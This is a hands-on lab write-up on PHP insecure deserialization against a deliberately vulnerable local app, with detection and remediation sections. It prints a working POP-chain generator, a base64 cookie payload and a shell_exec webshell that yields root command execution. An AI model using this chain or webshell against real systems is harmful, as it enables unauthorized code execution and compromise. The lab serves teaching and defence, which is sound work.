# Lab: Insecure Deserialization PHP

Find a serialised PHP object in a cookie, prove it reaches `unserialize()` by breaking it, then build a two-class property-oriented programming chain that writes a webshell into the document root without the application ever calling your code.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. The chain in
> step 6 writes an executable file into a web-served directory — that is the exploit, and it is the
> reason the target is a throwaway container bound to 127.0.0.1.

**Module:** Serialization-and-Templating · **Target:** self-built PHP 8.2.33 application (`php:8.2-cli`) · **Difficulty:** Advanced · **Time:** ~60 min · **OWASP:** A08:2021

> [!info] Provenance — this lab was executed
> The target is two short PHP files printed in full below, so the lab is reproducible on any host
> with Docker. Every cookie value, serialised string, response body, PHP notice, fatal-error stack
> trace and directory listing was captured on the authoring host against `php:8.2-cli`
> (PHP 8.2.33) bound to `127.0.0.1:8084`. Byte offsets in the error messages depend on the exact
> payload you send; the *shape* of the message is the reproducible part.

## Objective

Get code execution on a server that never deserialises anything you would call code. You will
recognise a serialised PHP object on sight, confirm from the outside that it is being passed to
`unserialize()` without seeing the source, discover the two classes whose magic methods can be
strung together into a chain, build that chain with a generator script that redefines only the class
*shapes*, and fire it with a single cookie. The proof is a file named `pwn.php` in the container's
document root that you never uploaded, returning
`PWNED:uid=0(root) gid=0(root) groups=0(root)` when requested.

## Prerequisites

Knowledge:

- PHP's serialisation format well enough to read `O:11:"Preferences":2:{…}` without a reference —
  see [[Insecure-Deserialization]]. Step 2 walks the grammar.
- PHP magic methods, especially `__destruct`, `__wakeup`, `__toString` and `__call`, and *when* each
  fires. `__destruct` running at the end of the request is why this attack needs no cooperation from
  the application.
- The idea of a **POP chain** — property-oriented programming — from
  [[Insecure-Deserialization-Chains]]: an entry gadget with a magic method, and a sink gadget with a
  dangerous operation, connected through a property.
- PHP sinks worth reaching, from [[PHP-Sink-Taxonomy]].

Tooling:

- Docker, `curl`, `php` (CLI, for the generator script — any 7.x or 8.x will do; the generator does
  not need to match the target's version).
- **Not required:** `phpggc`, the PHP gadget-chain generator, which is the professional equivalent
  of step 5 for real frameworks (Laravel, Symfony, Monolog, Doctrine, Guzzle). It is not installed
  on the authoring host. It is also the wrong tool for this lab — the chain here is two bespoke
  classes, and building it by hand is the skill that lets you use `phpggc` intelligently later.
- **Not required:** `ysoserial`, which is the Java equivalent — see [[ysoserial]] and
  [[Lab-WebGoat-Deserialization]] for that side of the family.

## Environment Setup

```bash
ss -tlnp | grep -E ':8084\b' || echo 'free'
```

The application. Two files, and every class in it exists for a plausible reason:

```php
<?php
// deser-lab — deliberately vulnerable PHP app. Local use only.
require __DIR__ . '/../src/classes.php';

// The application keeps user preferences in a cookie as a serialised object.
if (isset($_COOKIE['prefs'])) {
    // VULNERABLE: attacker-controlled bytes handed straight to unserialize().
    $prefs = unserialize(base64_decode($_COOKIE['prefs']));
} else {
    $prefs = new Preferences('light', 'en_GB');
    setcookie('prefs', base64_encode(serialize($prefs)));
}

$theme = ($prefs instanceof Preferences) ? $prefs->theme : 'light';
$lang  = ($prefs instanceof Preferences) ? $prefs->lang  : 'en_GB';

header('Content-Type: text/html; charset=utf-8');
echo "<!doctype html><title>Preferences</title>";
echo "<h1>Preferences</h1><p>theme=" . htmlspecialchars($theme)
   . " lang=" . htmlspecialchars($lang) . "</p>\n";
```

```php
<?php
// Plain data object the application actually stores in the cookie.
class Preferences
{
    public $theme;
    public $lang;

    public function __construct($theme = 'light', $lang = 'en_GB')
    {
        $this->theme = $theme;
        $this->lang  = $lang;
    }
}

// Entry gadget: any object of this class runs code when it is destroyed,
// which for an unserialised object is the end of the request.
class Session
{
    public $handler;
    public $id;

    public function __destruct()
    {
        if ($this->handler !== null) {
            $this->handler->close();
        }
    }
}

// Intended handler — close() is a no-op, so the application looks harmless.
class NullSessionHandler
{
    public function close() { /* nothing to flush */ }
}

// Sink gadget: a legitimate class used elsewhere to flush a cache entry.
class CacheWriter
{
    public $file;
    public $buffer;

    public function close()
    {
        file_put_contents($this->file, $this->buffer);
    }
}
```

```bash
mkdir -p /tmp/awast-labs/deser-lab/public /tmp/awast-labs/deser-lab/src
cd /tmp/awast-labs/deser-lab
# save the blocks above as public/index.php and src/classes.php, then:

docker run -d --name deser-lab \
  -v /tmp/awast-labs/deser-lab:/app -w /app/public \
  -p 127.0.0.1:8084:80 \
  php:8.2-cli php -S 0.0.0.0:80
sleep 2
curl -s -D - http://127.0.0.1:8084/ | grep -iE '^set-cookie|<p>'
```

```text
Set-Cookie: prefs=TzoxMToiUHJlZmVyZW5jZXMiOjI6e3M6NToidGhlbWUiO3M6NToibGlnaHQiO3M6NDoibGFuZyI7czo1OiJlbl9HQiI7fQ%3D%3D
<!doctype html><title>Preferences</title><h1>Preferences</h1><p>theme=light lang=en_GB</p>
```

> [!note] Nothing in this application is unusual
> There is no `eval`, no `system`, no upload, and no obviously dangerous class. `CacheWriter` is the
> sort of class every codebase has. The vulnerability is one function call on one line of untrusted
> input, and the exploit is assembled entirely from code the developers wrote on purpose. That is
> what makes this class hard to spot in review and worth practising.

## Walkthrough

### 1. Notice the cookie

Base64 in a cookie is worth one decode, always:

```bash
python3 -c "
import base64, urllib.parse
c = 'TzoxMToiUHJlZmVyZW5jZXMiOjI6e3M6NToidGhlbWUiO3M6NToibGlnaHQiO3M6NDoibGFuZyI7czo1OiJlbl9HQiI7fQ%3D%3D'
print(base64.b64decode(urllib.parse.unquote(c)).decode())"
```

```text
O:11:"Preferences":2:{s:5:"theme";s:5:"light";s:4:"lang";s:5:"en_GB";}
```

That is a serialised PHP object, and it is recognisable at a glance once you have seen one. Other
formats you will meet in the same position: Java's `AC ED 00 05` header, which base64-encodes to a
string starting `rO0AB`; Python pickle, often starting `gASV` in base64; .NET's
`AAEAAAD/////` for `BinaryFormatter`. Each is a different exploitation path and the same root cause.

### 2. Read the grammar

The format is a self-describing, length-prefixed tree. You need to be able to write it by hand,
because every payload in this lab is written by hand:

| Token | Meaning |
| --- | --- |
| `O:11:"Preferences":2:{…}` | Object, class name 11 bytes long, 2 properties |
| `s:5:"theme"` | String, 5 bytes |
| `i:42` | Integer |
| `b:1` | Boolean true |
| `N;` | Null |
| `a:2:{i:0;s:1:"a";i:1;s:1:"b";}` | Array with 2 elements |
| `s:7:"\0*\0name"` | A **protected** property — the name is wrapped in null bytes |
| `s:16:"\0ClassName\0name"` | A **private** property — wrapped with the declaring class name |

The lengths are byte counts and **must be correct**; a wrong length aborts the parse. That
brittleness is the detection primitive in step 3.

### 3. Confirm the sink from the outside

You do not have the source on a real target. Prove the cookie reaches `unserialize()` by breaking it
in a way only a deserialiser could complain about — declare a string longer than the bytes that
follow it:

```bash
curl -s -b "prefs=$(php -r 'echo base64_encode("O:11:\"Preferences\":2:{s:5:\"theme\";s:99:\"light\";}");')" \
  http://127.0.0.1:8084/ | head -c 200
```

```text
<br />
<b>Notice</b>:  unserialize(): Error at offset 36 of 48 bytes in <b>/app/public/index.php</b> on line <b>8</b><br />
```

`unserialize(): Error at offset 36 of 48 bytes` names the function, the file and the line. That is a
confirmed sink. In a hardened deployment with `display_errors = Off` this notice goes to the error
log instead, and your black-box tells become subtler: a 500 where a 200 belongs, a response-time
change, or the application silently falling back to defaults — which is what happens here when the
object cannot be built. Try a length that is *too short* as well; the two failure modes sometimes
differ.

### 4. Confirm the object is really constructed

A parse that succeeds is not proof that anything happened. Serialise a class the target does not
have and see whether it is tolerated:

```bash
curl -s -b "prefs=$(php -r 'echo base64_encode("O:9:\"NoSuchCls\":0:{}");')" http://127.0.0.1:8084/
```

```text
<!doctype html><title>Preferences</title><h1>Preferences</h1><p>theme=light lang=en_GB</p>
```

No error. PHP does not reject an unknown class — it creates a `__PHP_Incomplete_Class` placeholder
and carries on. That is worth knowing in both directions: as an attacker it means a failed guess at
a class name is silent, so you must brute-force class names by their *effects*; as a defender it
means `unserialize()` will happily accept garbage without telling you.

Now change one property of the *legitimate* object and watch the application obey:

```bash
NEW=$(php -r 'echo base64_encode("O:11:\"Preferences\":2:{s:5:\"theme\";s:4:\"dark\";s:4:\"lang\";s:5:\"fr_FR\";}");')
curl -s -b "prefs=$NEW" http://127.0.0.1:8084/ | grep -o '<p>.*</p>'
```

```text
<p>theme=dark lang=fr_FR</p>
```

The object graph is fully attacker-controlled. Everything from here is a question of which classes
are available and what their magic methods do.

### 5. Find the gadgets

A POP chain needs two things:

- an **entry gadget** — a class with a magic method that runs *by itself*. `__destruct` is the best
  because it fires at the end of every request whether or not the application touches the object;
  `__wakeup` fires during `unserialize()` itself; `__toString` needs the object to be printed;
  `__call` needs an undefined method to be invoked on it.
- a **sink gadget** — a method containing something dangerous, reachable from the entry gadget
  through a property you control.

In this application, `Session::__destruct()` calls `$this->handler->close()`. The developer meant
`$handler` to be a `NullSessionHandler`, whose `close()` does nothing. But `$handler` is just a
property, and after `unserialize()` **you** decide what class it holds. `CacheWriter::close()` calls
`file_put_contents($this->file, $this->buffer)` — a write primitive with both arguments under your
control.

That is the chain: `Session::__destruct()` → `CacheWriter::close()` → `file_put_contents()`.

Black-box, without the source, you discover this by probing — and PHP is unusually generous about
it. Set `handler` to an object of a class that exists but has no `close()` method:

```bash
curl -s -b "prefs=$(php -r 'echo base64_encode("O:7:\"Session\":2:{s:7:\"handler\";O:11:\"Preferences\":0:{}s:2:\"id\";s:1:\"x\";}");')" \
  http://127.0.0.1:8084/ | tail -c 300
```

```text
<b>Fatal error</b>:  Uncaught Error: Call to undefined method Preferences::close() in /app/src/classes.php:25
Stack trace:
#0 [internal function]: Session-&gt;__destruct()
#1 {main}
  thrown in <b>/app/src/classes.php</b> on line <b>25</b><br />
```

The stack trace confirms `Session->__destruct()` fired, names the method it tried to call
(`close()`), and discloses the source path and line. From here you know exactly what shape the sink
gadget must have, and you can hunt for a class that provides it. In a framework application the
answer is usually already published — that is what `phpggc` is: a catalogue of chains found this way
in Laravel, Symfony, Monolog, Doctrine and Guzzle. See [[Insecure-Deserialization-Chains]].

### 6. Build and fire the chain

The generator only needs the class *names* and *property names* to match. The method bodies are
never used on your side — you are producing bytes, not behaviour:

```php
<?php
// Attacker-side generator. These class definitions only need to match the
// target's *names and property names* — the bodies are never used here.
class CacheWriter { public $file; public $buffer; }
class Session    { public $handler; public $id; }

$w = new CacheWriter();
$w->file   = '/app/public/pwn.php';
$w->buffer = '<?php echo "PWNED:"; echo shell_exec($_GET["c"]); ?>';

$s = new Session();
$s->handler = $w;
$s->id      = 'x';

echo serialize($s), "\n";
echo base64_encode(serialize($s)), "\n";
```

```bash
php gadget.php
```

```text
O:7:"Session":2:{s:7:"handler";O:11:"CacheWriter":2:{s:4:"file";s:19:"/app/public/pwn.php";s:6:"buffer";s:52:"<?php echo "PWNED:"; echo shell_exec($_GET["c"]); ?>";}s:2:"id";s:1:"x";}
Tzo3OiJTZXNzaW9uIjoyOntzOjc6ImhhbmRsZXIiO086MTE6IkNhY2hlV3JpdGVyIjoyOntzOjQ6ImZpbGUiO3M6MTk6Ii9hcHAvcHVibGljL3B3bi5waHAiO3M6NjoiYnVmZmVyIjtzOjUyOiI8P3BocCBlY2hvICJQV05FRDoiOyBlY2hvIHNoZWxsX2V4ZWMoJF9HRVRbImMiXSk7ID8+Ijt9czoyOiJpZCI7czoxOiJ4Ijt9
```

Read the serialised string once before sending it — the nesting is visible, and being able to read
it is what lets you debug a chain that does not fire.

```http
GET / HTTP/1.1
Host: 127.0.0.1:8084
Cookie: prefs=Tzo3OiJTZXNzaW9uIjoyOntzOjc6ImhhbmRsZXIiO086MTE6IkNhY2hlV3JpdGVyIjoyOntzOjQ6ImZpbGUiO3M6MTk6Ii9hcHAvcHVibGljL3B3bi5waHAiO3M6NjoiYnVmZmVyIjtzOjUyOiI8P3BocCBlY2hvICJQV05FRDoiOyBlY2hvIHNoZWxsX2V4ZWMoJF9HRVRbImMiXSk7ID8+Ijt9czoyOiJpZCI7czoxOiJ4Ijt9
```

```bash
PAY=$(php gadget.php | tail -1)
curl -s -b "prefs=$PAY" http://127.0.0.1:8084/ | grep -o '<p>.*</p>'
```

```text
<p>theme=light lang=en_GB</p>
```

**The response is completely normal.** No error, no delay, no change in content — the page shows the
default preferences because the unserialised object is not a `Preferences`, so the `instanceof` check
falls through to the defaults. An attacker fires this once and the application looks fine. Check what
actually happened:

```bash
docker exec deser-lab ls -l /app/public/
```

```text
total 8
-rw-rw-r-- 1 1002 1002 834 Aug 20 15:35 index.php
-rw-r--r-- 1 root root  52 Aug 20 15:35 pwn.php
```

```bash
curl -s 'http://127.0.0.1:8084/pwn.php?c=id;uname%20-sr'
```

```text
PWNED:uid=0(root) gid=0(root) groups=0(root)
Linux 6.19.14+kali-amd64
```

Remote code execution from one cookie. Note the ownership: the shell was written by the web process,
which in this stock image runs as root — a realistic and common configuration, and a multiplier on
every finding of this type.

Trace what happened, because the mechanism is the whole lesson. The application called
`unserialize()`. PHP built a `Session` object with a `CacheWriter` in its `handler` property. The
application then ignored it — the `instanceof` check rejected it and it went out of scope. At the end
of the request PHP's garbage collector destroyed it, which invoked `Session::__destruct()`, which
called `close()` on whatever `handler` held. **The application never called a single line of your
code on purpose.** The vulnerability is that `unserialize()` on untrusted input hands the attacker
a constructor for arbitrary object graphs, and PHP's magic methods then run those graphs for free.

### 7. Where else to look

The same primitive appears anywhere serialised state crosses a trust boundary:

- Cookies and hidden form fields, as here.
- Cache entries and session files, when the session handler stores serialised data an attacker can
  influence — this is a *second-order* route, and see [[Second-Order-SQL-Injection]] for the
  analogous pattern in a different class.
- Message queues, and any inter-service payload that is not signed.
- File uploads processed by a library that deserialises metadata.
- PHP's `phar://` stream wrapper, which deserialises a Phar archive's metadata on **any** filesystem
  operation against the path — `file_exists()`, `is_dir()`, `getimagesize()`. That turns a file-path
  injection anywhere in the application into a deserialisation sink with no `unserialize()` call in
  sight. It is the most important variant to remember and the least often checked.

Sinks in the other ecosystems, for orientation: Java's `ObjectInputStream.readObject()`
([[ysoserial]], [[Java-Sink-Taxonomy]]), Python's `pickle.loads()` ([[Python-Sink-Taxonomy]]), .NET's
`BinaryFormatter` ([[DotNet-Sink-Taxonomy]]), and Node's `node-serialize`
([[Node-JS-Sink-Taxonomy]]).

### 8. Test the two fixes

**Fix A — keep `unserialize()`, forbid every class but one.** PHP 7.0 added a second argument for
exactly this:

```php
$prefs = unserialize($raw, ['allowed_classes' => [Preferences::class]]);
```

```bash
docker exec deser-lab rm -f /app/public/pwn.php
curl -s -b "prefs=$PAY" http://127.0.0.1:8084/allowed.php
docker exec deser-lab sh -c 'ls /app/public/pwn.php 2>&1'
```

```text
<p>class=__PHP_Incomplete_Class accepted=no</p>
ls: cannot access '/app/public/pwn.php': No such file or directory
```

The `Session` object was downgraded to a `__PHP_Incomplete_Class`, which has no `__destruct`, so the
chain never started and the file was not recreated. This is a real control and the right emergency
fix for legacy code — but it is only as good as the allow-list, and one forgotten class re-opens the
door.

**Fix B — do not deserialise objects at all.** Use a data format that has no object semantics, and
authenticate it so it cannot be tampered with:

```php
<?php
$secret = 'server-side-hmac-key';   // from the environment, never in source

function prefs_encode(Preferences $p, string $secret): string {
    $json = json_encode(['theme' => $p->theme, 'lang' => $p->lang]);
    return base64_encode($json) . '.' . hash_hmac('sha256', $json, $secret);
}

function prefs_decode(?string $cookie, string $secret): Preferences {
    if ($cookie === null || substr_count($cookie, '.') !== 1) return new Preferences();
    [$b64, $mac] = explode('.', $cookie, 2);
    $json = base64_decode($b64, true);
    if ($json === false) return new Preferences();
    if (!hash_equals(hash_hmac('sha256', $json, $secret), $mac)) return new Preferences();
    $data = json_decode($json, true);
    if (!is_array($data)) return new Preferences();

    // Allow-list the values too, not just the shape.
    $themes = ['light', 'dark'];
    $langs  = ['en_GB', 'fr_FR'];
    return new Preferences(
        in_array($data['theme'] ?? '', $themes, true) ? $data['theme'] : 'light',
        in_array($data['lang']  ?? '', $langs,  true) ? $data['lang']  : 'en_GB'
    );
}
```

```bash
curl -s -b "prefs=$PAY" http://127.0.0.1:8084/fixed.php
```

```text
<p>theme=light lang=en_GB</p>
<p>cookie would be: eyJ0aGVtZSI6ImxpZ2h0IiwibGFuZyI6ImVuX0dCIn0=.f8e2bc3dec5cbbe1cebc69520ac51477fc62ffb43b8435800e3def89b94fef7d</p>
```

The chain is rejected because the MAC does not verify, and `json_decode` cannot construct an object
even if it did. Note `hash_equals()` rather than `===` — a timing-safe comparison, because a MAC
compared byte by byte is a byte-at-a-time oracle. See [[Cryptographic-Vulnerabilities]].

## Expected Result

> [!success] Proof of exploitation
> Sending `Cookie: prefs=Tzo3OiJTZXNzaW9uIjoy…` produces an entirely ordinary response
> (`<p>theme=light lang=en_GB</p>`) while creating a file the application never wrote:
> `docker exec deser-lab ls -l /app/public/` shows `-rw-r--r-- 1 root root 52 … pwn.php`. Requesting
> `http://127.0.0.1:8084/pwn.php?c=id` returns
> `PWNED:uid=0(root) gid=0(root) groups=0(root)`. Against the `allowed_classes` variant the same
> cookie yields `class=__PHP_Incomplete_Class accepted=no` and no file is created.

## Detection

| Source | Signal |
| --- | --- |
| Web server access log — the **trigger** | Almost nothing. The exploit is `GET /` with a cookie, returning 200 with a normal-length body. The payload is in a *header*, which the common log format does not record. This is the hardest part of the class to detect and the reason it is rated as it is. |
| Web server access log — the **follow-up** | Where it becomes visible: `"GET /pwn.php?c=id HTTP/1.1"` — a request for a file that is not part of the application. Comparing served paths against a manifest of shipped files is a cheap, high-signal control. |
| Request header inspection (WAF / proxy) | Realistic and effective. A cookie or parameter whose base64 decodes to something starting `O:`, `a:`, `rO0AB` (Java) or `gASV` (pickle) is a serialised object crossing a trust boundary. Legitimate applications almost never need one, so the false-positive rate is low — but you must decode before matching. |
| PHP error log | Strong during the *reconnaissance* phase, which comes first: `unserialize(): Error at offset 36 of 48 bytes` from step 3, and the `Uncaught Error: Call to undefined method Preferences::close()` with a `Session->__destruct()` frame from step 5. A burst of malformed-serialisation notices is an attacker mapping your gadgets. Alert on it. |
| Filesystem monitoring | The definitive detection for *this* chain: a new `.php` file appearing under the document root, written by the web process. `auditd`, or a periodic manifest diff, catches it regardless of how the write was achieved. |
| Process ancestry | Fires when the shell is used rather than when it is planted — `php`/`php-fpm` spawning `sh`. Late, but unambiguous. |
| Integrity monitoring of the deployed tree | The generalisation of the two rows above, and the control that also catches uploads, template writes and config tampering. |

What a defender would **not** see: the successful exploit produced no error, no unusual status code,
no extra latency and no change in the rendered page. Every visible artefact in the list above is
either the attacker's *failed* attempts or the *consequence* of success. Detection tuned only to
error rates will see the reconnaissance and miss the exploitation — which is a reason to treat a
burst of deserialisation errors as an incident rather than as noise.

## Remediation

```php
<?php
// Corrected implementation, in order of preference.

// 1. BEST — do not deserialise objects from untrusted input at all. Use a data
//    format with no object semantics, and authenticate it.
$data = json_decode($json, true, 512, JSON_THROW_ON_ERROR);   // arrays and scalars only

// 2. If the payload must survive a round trip through the client, sign it.
$mac = hash_hmac('sha256', $json, $key);
if (!hash_equals($mac, $received)) { throw new RuntimeException('tampered'); }

// 3. LEGACY ONLY — if unserialize() cannot be removed, forbid every class.
$obj = unserialize($raw, ['allowed_classes' => false]);        // arrays and scalars only
// …or name exactly the classes you expect:
$obj = unserialize($raw, ['allowed_classes' => [Preferences::class]]);
```

Defence in depth, in priority order:

1. **Do not pass untrusted bytes to `unserialize()`.** JSON, or a schema-checked format, removes the
   class entirely. Everything below is mitigation.
2. **Keep the state on the server.** A session identifier plus a server-side record is smaller,
   faster and unforgeable. If the client never holds the object, there is nothing to tamper with.
3. **If serialised state must cross the boundary, authenticate it with an HMAC** using a
   server-only key and a timing-safe comparison. Note that a signature stops *tampering*, not
   *replay* — bind the payload to a session and an expiry.
4. **Use `allowed_classes`** wherever `unserialize()` survives, and prefer `false` to a list.
5. **Audit for `phar://` reachability.** Grep for filesystem functions whose path argument can be
   influenced by input, and constrain the schemes accepted. This is the sink most reviews miss.
6. **Do not run the web process as root**, and mount the document root read-only where the
   application does not need to write to it. Both would have blunted step 6: the first reduces what
   the shell can do, the second stops it being written at all.
7. **Monitor the deployed file tree for changes**, so that a successful chain becomes visible even
   though the request that fired it was not.

The tempting-but-wrong fixes are worth naming because both are common. **Encrypting the cookie**
without authenticating it stops nobody who can influence the plaintext through the application's own
features, and invites [[Padding-Oracle-Attacks]] besides. **Blocking the string `O:` in cookies**
fails to a nested payload, to an array wrapper (`a:1:{i:0;O:7:…}`), to alternative encodings, and to
any injection point other than the one you filtered.

## Cleanup

```bash
docker rm -f deser-lab
rm -rf /tmp/awast-labs/deser-lab
rm -f /tmp/awast-labs/gadget.php
```

Delete any browser cookie named `prefs` you set during testing — the payload cookie is a live
exploit and will fire against the next instance you point that browser at. Destroy the container
rather than reusing it: `pwn.php` is inside it.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `unserialize(): Error at offset …` when you did not intend it | A string length in a hand-written payload is wrong | Generate the payload with `serialize()` rather than typing it; count bytes, not characters |
| Page renders normally and no file appears | The cookie was URL-encoded twice, or `+`/`=` in the base64 were mangled | Pass the payload with `curl -b` as shown; if setting it in a browser, URL-encode once |
| `Call to undefined method …::close()` | The `handler` property holds the wrong class | Expected during step 5 — it is the discovery oracle; for step 6, use `CacheWriter` |
| File is created but the shell returns raw source | The target path is outside the document root or the extension is not routed to PHP | Write to `/app/public/…` with a `.php` extension |
| `file_put_contents(): Failed to open stream: Permission denied` | The web process cannot write to that directory | Pick a writable path; on a real target this is a common and welcome obstacle |
| `docker: port is already allocated` | 8084 is in use | Pick a free port and update the URLs |
| The `allowed_classes` test still writes the file | You hit `index.php` instead of `allowed.php` | Check the path in the request |

## References

- [PHP Manual — `unserialize`](https://www.php.net/manual/en/function.unserialize.php) — states plainly that unserializing untrusted data is dangerous, and documents the `allowed_classes` option added in PHP 7.0.
- [PHP Manual — Object serialization](https://www.php.net/manual/en/language.oop5.serialization.php) and [Magic methods](https://www.php.net/manual/en/language.oop5.magic.php) — the format read in step 2 and the `__destruct` semantics the chain relies on.
- [PHP Manual — Phar `phar://` stream wrapper](https://www.php.net/manual/en/phar.using.intro.php) — the metadata-deserialisation route mentioned in step 7.
- [PHP Manual — `hash_equals`](https://www.php.net/manual/en/function.hash-equals.php) — the timing-safe comparison used in Fix B.
- [OWASP Cheat Sheet Series — Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html) — per-language guidance the Remediation section follows.
- [OWASP Web Security Testing Guide — Testing for Object Injection](https://owasp.org/www-project-web-security-testing-guide/) — the black-box methodology behind steps 3 to 5.
- [phpggc — ambionics/phpggc](https://github.com/ambionics/phpggc) — the published gadget-chain catalogue for real PHP frameworks; not installed on the authoring host and not needed for this lab.
- [CWE-502: Deserialization of Untrusted Data](https://cwe.mitre.org/data/definitions/502.html) — the weakness class; OWASP Top Ten 2021 category A08:2021 Software and Data Integrity Failures.

## Related

- [[Insecure-Deserialization]] — the technique note this lab puts into practice.
- [[Insecure-Deserialization-Chains]] — POP chains in depth, including the published framework chains this lab's hand-built one stands in for.
- [[PHP-Sink-Taxonomy]] — the dangerous calls to look for when hunting a sink gadget in PHP source.
- [[PHP-Code-Injection]] — the more direct route to the same outcome when one exists.
- [[ysoserial]] — the Java equivalent of the generator in step 6.
- [[Lab-WebGoat-Deserialization]] — the same class against a Java target.
- [[Java-Sink-Taxonomy]] · [[Python-Sink-Taxonomy]] · [[DotNet-Sink-Taxonomy]] · [[Node-JS-Sink-Taxonomy]] — the equivalent sinks in the other ecosystems named in step 7.
- [[ASP-NET-ViewState-Attacks]] — a signed serialised blob in a hidden field, and what happens when the key leaks.
- [[Cryptographic-Vulnerabilities]] — why Fix B signs rather than encrypts, and why it uses `hash_equals`.
- [[Padding-Oracle-Attacks]] — the failure mode of the tempting "just encrypt the cookie" fix.
- [[Lab-Secure-Code-Review-Walkthrough]] — finding this class by reading source instead of probing.
- [[Session-Puzzling]] — the neighbouring failure where client-held state is trusted without being executable.
